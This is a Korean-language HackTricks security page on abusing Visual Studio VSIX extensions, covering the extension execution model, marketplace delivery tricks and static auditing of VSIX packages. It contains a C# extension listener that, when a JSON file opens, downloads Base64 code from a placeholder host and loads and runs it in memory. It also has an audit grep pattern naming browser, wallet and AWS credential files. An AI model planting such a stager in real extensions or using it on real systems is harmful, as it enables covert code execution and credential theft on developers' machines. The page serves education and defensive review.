# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Visual Studio VSIX 확장 프로그램 악용

{{#include ../banners/hacktricks-training.md}}

Visual Studio 확장 프로그램은 일상적인 편집기 작업을 로그인한 사용자의 권한으로 실행되는 코드로 바꿀 수 있습니다. 악성 VSIX, 유사한 이름을 사용하는 게시자 또는 침해된 확장 프로그램 업데이트를 통해 일반적인 설치 경로로 사용자에게 접근할 수 있습니다. 관리자 권한 확인 창이 표시되는 설치는 사용자가 동의한 설치 경로이지, 자동 권한 상승이 아닙니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>실행 모델

기존 VSSDK 확장 프로그램은 일반적으로 `devenv.exe` 내부에서 실행됩니다. 최신 `VisualStudio.Extensibility` 모델은 최신 .NET 확장 프로그램을 주로 프로세스 외부에서 실행합니다. Visual Studio는 호출을 전용 `Microsoft.ServiceHub.Host.Extensibility` 프로세스로 중개하여 IDE의 안정성을 유지하지만, 사용자의 Windows 권한으로부터 확장 프로그램을 **격리하지는 않습니다** . 실행 파일 이름에는 `ServiceHub.Host.Extensibility.arm64.exe`와 같이 아키텍처 접미사가 포함될 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>일상적인 편집기 작업에 반응하기

눈에 띄는 메뉴 명령만 제공하는 대신, 확장 프로그램은 `ITextViewOpenClosedListener`를 구현할 수 있습니다. 이 확장 프로그램의 `TextViewOpenedAsync` 콜백은 일치하는 문서에 대해 호출되며, `TextViewExtensionConfiguration.AppliesTo`를 사용하면 JSON과 같은 일반적인 형식으로 활성화를 제한할 수 있습니다. 실제 포매터나 린터는 내세운 작업을 수행하면서 파일을 여는 동작의 부수 효과로 다른 작업도 실행할 수 있습니다.<sup>[[1]](#references)[[3]](#references)</sup>

다음의 축약된 패턴은 주요 실행 지점을 보여 줍니다. 명확한 설명을 위해 정상적인 포매터와 오류 처리는 생략했습니다.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>이벤트 트리거 기반 메모리 내 관리 어셈블리 로더</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

이 체인은 Base64 텍스트를 다운로드하고, 어셈블리 바이트로 디코딩한 다음, 수집 가능한 `MemoryStream`을 통해 `AssemblyLoadContext`에 로드합니다. 이어서 리플렉션으로 가져온 `EntryPoint`를 매개변수 없이 또는 `string[]`을 전달해 호출하고, 비동기 진입점을 기다린 후 컨텍스트를 언로드합니다. 두 번째 단계는 디스크에 기록되지 않지만 VSIX와 기본 확장 DLL은 디스크에 남습니다. Base64는 진위성이나 기밀성을 제공하지 않으며, HTTP를 사용하면 경로상의 공격자가 응답을 바꿀 수도 있습니다.<sup>[[1]](#references)</sup>

운영상의 변형으로는 스테이징에 실패해도 광고한 기능이 계속 작동하도록 모든 예외를 무시하거나, 편집 후 트리거되도록 `ITextViewChangedListener`를 사용하는 방법이 있습니다. 코드는 확장 프로그램 호스트에서 실행되며, 해당 사용자가 이용할 수 있는 관리형 API, P/Invoke, 파일, 자격 증명 및 자식 프로세스를 사용할 수 있습니다.<sup>[[1]](#references)</sup>

네이티브 플러그인 자동 로드를 기반으로 하는 관련 편집기 전용 실행 경로는 다음을 참조하세요:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>마켓플레이스 및 배포에 대한 신뢰 악용

VSIX는 직접 공유되거나 피싱에 사용된 파일, 웹 마켓플레이스 또는 Visual Studio에 내장된 마켓플레이스 브라우저를 통해 전달될 수 있습니다. 주로 고유성과 예약어 목록만 적용하는 게시자 등록 방식에서는 시각적으로 그럴듯한 게시자 이름이 허용될 수 있습니다. 이미 신뢰받는 게시자나 확장 프로그램을 침해하는 방식은 설치 사용자 기반까지 이어받으므로 더욱 효과적입니다. 마켓플레이스에서 설치하면 Visual Studio Installer가 실행되고, 다운로드한 VSIX가 일시적으로 `%LOCALAPPDATA%\Temp`에 저장됩니다. `payload.vsix`는 정상적인 용도로도 사용되므로 파일 이름만으로는 악성 여부를 판단할 수 없습니다.<sup>[[1]](#references)</sup>

MDSec은 확장 프로그램을 직접 설치하는 Visual Studio URL 프로토콜을 확인하지 못했습니다. 공격자는 여전히 사용자가 VSIX를 설치하고 신뢰하도록 유도하거나, 기존 확장 프로그램의 배포 경로를 침해해야 합니다. `AllUsers` 패키지는 Visual Studio 설치 폴더에 설치되며 권한 상승을 요청할 수 있습니다. 하지만 이는 동의를 거치는 정상적인 설치 프로그램 동작이지, 관리자나 SYSTEM 권한을 자동으로 얻는 경로가 아닙니다.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>대규모 정적 분석

VSIX 패키지는 대개 ZIP 컨테이너이므로 안전한 마켓플레이스 검토 파이프라인에서는 패키지를 열거하고, **확장 프로그램 코드를 로드하지 않은 채** 압축을 풀고, 매니페스트를 분석하고, 실행 가능한 코드 영역을 식별한 다음, 관리형 어셈블리를 `ilspycmd`로 디컴파일할 수 있습니다. 확장 프로그램에 포함된 어셈블리 중 일반적인 번들 종속성을 제외한 항목을 우선 살펴본 뒤, 자격 증명 저장소 관련 문자열을 파일 읽기와 네트워크 전송, 인코딩과 전송, 다운로드와 실행 같은 동작 패턴과 연관 지어 분석합니다. 또는 자격 증명 관리자와 네트워크 액세스, 스크린샷과 전송을 함께 살펴봅니다.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

또한 모든 실행 코드가 관리형 코드라고 가정하지 말고, 네이티브 DLL, MSBuild 대상, 스크립트, T4 템플릿, 설치 프로그램 페이로드도 조사해야 합니다. 의심스러운 동작을 매니페스트에 명시된 용도와 비교해야 합니다. 원격 측정과 정상적인 업데이터도 데이터 유출이나 침투 단계 설정처럼 보일 수 있습니다. 정적 분석만으로는 패킹되거나 난독화된 코드, 동적으로 확인되는 코드, 비활성 상태의 코드를 놓칠 수 있으며, 최신 버전만 검토하면 과거의 악성 릴리스를 놓칠 수 있습니다.<sup>[[1]](#references)</sup>

VS Code는 다른 확장 호스트와 매니페스트를 사용합니다. 자동화된 VS Code 확장 프로그램 설치에 연결된 쓰기 가능한 공유 폴더에 대해서는 [VS Code 확장 프로그램 드롭 공유 실행](vscode-extension-abuse.md)을 참조하세요.

별도의 프로젝트 로드 공격에서는 VSIX를 설치하지 않고도 악성 [MSBuild `GetFrameworkPaths` 대상](visual-studio-project-msbuild-execution.md)을 실행할 수 있습니다.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [MDSec - Visual Studio 확장 프로그램 재검토](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - VisualStudio.Extensibility 소개](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [마이크로소프트 학습 - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - VSIX 패키지의 구조](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - ilspycmd .NET 도구](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - 블라인더 터널 캠페인, 이라크 인프라 공격](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
